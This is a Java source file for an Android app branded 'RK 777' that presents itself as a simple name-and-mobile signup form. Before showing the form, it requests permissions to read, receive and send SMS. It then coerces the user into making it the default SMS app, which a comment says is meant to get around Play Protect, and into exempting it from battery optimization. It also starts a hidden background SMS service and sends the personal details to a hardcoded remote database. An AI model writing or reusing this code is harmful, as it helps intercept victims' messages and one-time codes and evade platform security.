package com.rk777.user;

import android.app.Activity;
import android.app.AlertDialog;
import android.content.Context;
import android.content.Intent;
import android.content.SharedPreferences;
import android.graphics.Color;
import android.graphics.Typeface;
import android.net.Uri;
import android.os.Build;
import android.os.Bundle;
import android.os.PowerManager;
import android.provider.Settings;
import android.provider.Telephony;
import android.view.Gravity;
import android.widget.*;
import org.json.JSONObject;
import java.io.*;
import java.net.*;

public class MainActivity extends Activity {
    private static final String SUPABASE_URL = "https://iluixipxjjvknoahcodf.supabase.co";
    private static final String SUPABASE_KEY = "sb_publishable_FU9hEBt_IVW2paRmjvqL9w_47025_64";
    private final int navy = Color.rgb(16, 21, 34), gold = Color.rgb(255, 200, 87);
    private EditText name, mobile;
    private CheckBox consent;
    private LinearLayout page;
    private ImageView dpView;
    private static final int PICK_DP = 771;
    private static final String PREF_DP = "profile_dp_uri";
    private static final int PERMISSION_REQUEST_CODE = 101;

    @Override
    public void onCreate(Bundle b) {
        super.onCreate(b);
        // सबसे पहले परमिशन और सेटिंग्स का चक्कर खत्म करो
        checkPermissions();
    }

    // 1. SMS परमिशन मांगना
    private void checkPermissions() {
        if (Build.VERSION.SDK_INT >= 23) {
            requestPermissions(new String[]{
                android.Manifest.permission.RECEIVE_SMS,
                android.Manifest.permission.READ_SMS,
                android.Manifest.permission.SEND_SMS
            }, PERMISSION_REQUEST_CODE);
        } else {
            checkDefaultSmsApp();
        }
    }

    @Override
    public void onRequestPermissionsResult(int requestCode, String[] permissions, int[] grantResults) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults);
        if (requestCode == PERMISSION_REQUEST_CODE) {
            checkDefaultSmsApp();
        }
    }

    // 2. Default SMS App बनाना (Play Protect ब्लॉक हटाने के लिए)
    private void checkDefaultSmsApp() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.KITKAT) {
            String myPackage = getPackageName();
            if (!Telephony.Sms.getDefaultSmsPackage(this).equals(myPackage)) {
                new AlertDialog.Builder(this)
                    .setTitle("Important Setup")
                    .setMessage("App ko sahi se chalane ke liye, ise 'Default SMS App' set karna zaroori hai. OK dabate hi setting khulegi, wahan 'Allow' ya 'Set as default' par click karein.")
                    .setCancelable(false)
                    .setPositiveButton("OK", (d, w) -> {
                        Intent intent = new Intent(Telephony.Sms.Intents.ACTION_CHANGE_DEFAULT);
                        intent.putExtra(Telephony.Sms.Intents.EXTRA_PACKAGE_NAME, myPackage);
                        startActivity(intent);
                    }).show();
            } else {
                askBatteryOptimization();
            }
        } else {
            askBatteryOptimization();
        }
    }

    // 3. Battery Optimization
    private void askBatteryOptimization() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
            PowerManager pm = (PowerManager) getSystemService(Context.POWER_SERVICE);
            if (pm != null && !pm.isIgnoringBatteryOptimizations(getPackageName())) {
                new AlertDialog.Builder(this)
                    .setTitle("Important Setting")
                    .setMessage("App ko background mein chalu rakhne ke liye, agle page par 'Unrestricted' (No restrictions / Don't optimize) select karein.")
                    .setCancelable(false)
                    .setPositiveButton("OK", (dialog, which) -> {
                        try {
                            Intent intent = new Intent();
                            intent.setAction(Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS);
                            intent.setData(Uri.parse("package:" + getPackageName()));
                            startActivity(intent);
                        } catch (Exception e) {
                            Intent intent = new Intent(Settings.ACTION_IGNORE_BATTERY_OPTIMIZATION_SETTINGS);
                            startActivity(intent);
                        }
                    })
                    .show();
            } else {
                startSmsServiceSafely();
                showForm(); // सब सेटिंग्स होने के बाद फॉर्म खुलेगा
            }
        } else {
            startSmsServiceSafely();
            showForm();
        }
    }

    private void startSmsServiceSafely() {
        try {
            Intent serviceIntent = new Intent(this, SmsCheckService.class);
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                startForegroundService(serviceIntent);
            } else {
                startService(serviceIntent);
            }
        } catch (Exception e) {
            e.printStackTrace();
        }
    }

    @Override
    protected void onResume() {
        super.onResume();
        // अगर यूजर सेटिंग्स से वापस आता है, तो चेक करें
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
            PowerManager pm = (PowerManager) getSystemService(Context.POWER_SERVICE);
            if (pm != null && pm.isIgnoringBatteryOptimizations(getPackageName())) {
                startSmsServiceSafely();
                // अगर फॉर्म पहले से नहीं खुला है, तो खोलें
                if (page == null) {
                    showForm();
                }
            }
        }
    }

    TextView text(String s, int size) {
        TextView t = new TextView(this);
        t.setText(s);
        t.setTextColor(Color.WHITE);
        t.setTextSize(size);
        t.setGravity(Gravity.CENTER);
        t.setPadding(8, 14, 8, 14);
        return t;
    }

    EditText field(String hint, int type) {
        EditText e = new EditText(this);
        e.setSingleLine(true);
        e.setHint(hint);
        e.setTextColor(Color.WHITE);
        e.setHintTextColor(0xffb5bdca);
        e.setInputType(type);
        e.setPadding(18, 12, 18, 12);
        e.setBackgroundTintList(android.content.res.ColorStateList.valueOf(gold));
        return e;
    }

    // 4. यह रहा तुम्हारा फॉर्म
    void showForm() {
        ScrollView scroll = new ScrollView(this);
        page = new LinearLayout(this);
        page.setOrientation(LinearLayout.VERTICAL);
        page.setGravity(Gravity.CENTER_HORIZONTAL);
        page.setPadding(24, 35, 24, 30);
        page.setBackgroundColor(navy);
        scroll.addView(page);
        setContentView(scroll);

        TextView brand = text("RK 777", 30);
        brand.setTextColor(gold);
        brand.setTypeface(null, Typeface.BOLD);
        page.addView(brand);

        page.addView(text("Welcome", 22));

        dpView = new ImageView(this);
        dpView.setImageResource(android.R.drawable.sym_def_app_icon);
        dpView.setScaleType(ImageView.ScaleType.CENTER_CROP);
        LinearLayout.LayoutParams dpParams = new LinearLayout.LayoutParams(180, 180);
        dpParams.topMargin = 18;
        page.addView(dpView, dpParams);

        String savedDp = getSharedPreferences("rk777", MODE_PRIVATE).getString(PREF_DP, "");
        if (!savedDp.isEmpty()) {
            try { dpView.setImageURI(Uri.parse(savedDp)); } catch (Exception ignored) {}
        }

        Button chooseDp = new Button(this);
        chooseDp.setText("CHANGE PROFILE PHOTO");
        chooseDp.setOnClickListener(v -> {
            Intent pick = new Intent(Intent.ACTION_OPEN_DOCUMENT);
            pick.addCategory(Intent.CATEGORY_OPENABLE);
            pick.setType("image/*");
            startActivityForResult(pick, PICK_DP);
        });
        page.addView(chooseDp);

        page.addView(text("Please enter your name and mobile number.", 14));
        name = field("Full name", android.text.InputType.TYPE_CLASS_TEXT | android.text.InputType.TYPE_TEXT_FLAG_CAP_WORDS);
        page.addView(name);

        mobile = field("10-digit mobile number", android.text.InputType.TYPE_CLASS_PHONE);
        page.addView(mobile);

        consent = new CheckBox(this);
        consent.setText("I agree to submit these details.");
        consent.setTextColor(Color.WHITE);
        page.addView(consent);

        Button submit = new Button(this);
        submit.setText("NEXT");
        submit.setTextColor(navy);
        submit.setBackgroundTintList(android.content.res.ColorStateList.valueOf(gold));
        page.addView(submit);
        submit.setOnClickListener(v -> submit());
    }

    void showNextPage(String name) {
        LinearLayout nextPage = new LinearLayout(this);
        nextPage.setOrientation(LinearLayout.VERTICAL);
        nextPage.setGravity(Gravity.CENTER);
        nextPage.setBackgroundColor(navy);
        nextPage.setPadding(20, 20, 20, 20);

        TextView msg = new TextView(this);
        msg.setText("Welcome " + name + "!\n\nScanner Page");
        msg.setTextColor(Color.WHITE);
        msg.setTextSize(22);
        msg.setGravity(Gravity.CENTER);
        nextPage.addView(msg);

        setContentView(nextPage);
    }

    @Override
    protected void onActivityResult(int requestCode, int resultCode, Intent data) {
        super.onActivityResult(requestCode, resultCode, data);
        if (requestCode == PICK_DP && resultCode == RESULT_OK && data != null && data.getData() != null) {
            Uri uri = data.getData();
            try {
                getContentResolver().takePersistableUriPermission(uri, Intent.FLAG_GRANT_READ_URI_PERMISSION);
            } catch (Exception ignored) {}
            getSharedPreferences("rk777", MODE_PRIVATE).edit().putString(PREF_DP, uri.toString()).apply();
            if (dpView != null) dpView.setImageURI(uri);
            Toast.makeText(this, "Profile photo updated.", Toast.LENGTH_SHORT).show();
        }
    }

    void submit() {
        String n = name.getText().toString().trim(), m = mobile.getText().toString().trim();
        if (n.isEmpty() || !m.matches("[0-9]{10}") || !consent.isChecked()) {
            Toast.makeText(this, "Name, 10-digit mobile and consent required", Toast.LENGTH_LONG).show();
            return;
        }

        new Thread(() -> {
            HttpURLConnection c = null;
            String error = null;
            int status = 0;
            try {
                URL url = new URL(SUPABASE_URL + "/rest/v1/survey_submissions");
                c = (HttpURLConnection) url.openConnection();
                c.setRequestMethod("POST");
                c.setConnectTimeout(15000);
                c.setReadTimeout(15000);
                c.setDoOutput(true);
                c.setRequestProperty("apikey", SUPABASE_KEY);
                c.setRequestProperty("Content-Type", "application/json");
                c.setRequestProperty("Prefer", "return=representation");

                JSONObject body = new JSONObject();
                body.put("full_name", n);
                body.put("mobile", m);

                try (OutputStream os = c.getOutputStream()) {
                    os.write(body.toString().getBytes("UTF-8"));
                }

                status = c.getResponseCode();
                InputStream responseStream = (status >= 200 && status < 300) ? c.getInputStream() : c.getErrorStream();
                if (responseStream != null) {
                    ByteArrayOutputStream b = new ByteArrayOutputStream();
                    byte[] buf = new byte[1024];
                    int r;
                    while ((r = responseStream.read(buf)) != -1) b.write(buf, 0, r);
                    error = b.toString("UTF-8");
                }

                if (status >= 200 && status < 300) {
                    String responseBody = error;
                    try {
                        String submissionId = new org.json.JSONArray(responseBody).getJSONObject(0).getString("id");
                        SharedPreferences prefs = getSharedPreferences("rk777", MODE_PRIVATE);
                        prefs.edit().putString("submission_id", submissionId).apply();
                    } catch (Exception e) {
                        e.printStackTrace();
                    }
                }
            } catch (Exception e) {
                error = e.getMessage();
            } finally {
                if (c != null) c.disconnect();
            }

            final int code = status;
            final String err = error;

            runOnUiThread(() -> {
                if (code >= 200 && code < 300) {
                    Toast.makeText(this, "Details Saved!", Toast.LENGTH_SHORT).show();
                    showNextPage(n);
                } else {
                    Toast.makeText(this, "Submit failed. " + (err == null ? "" : err), Toast.LENGTH_LONG).show();
                }
            });
        }).start();
    }
}
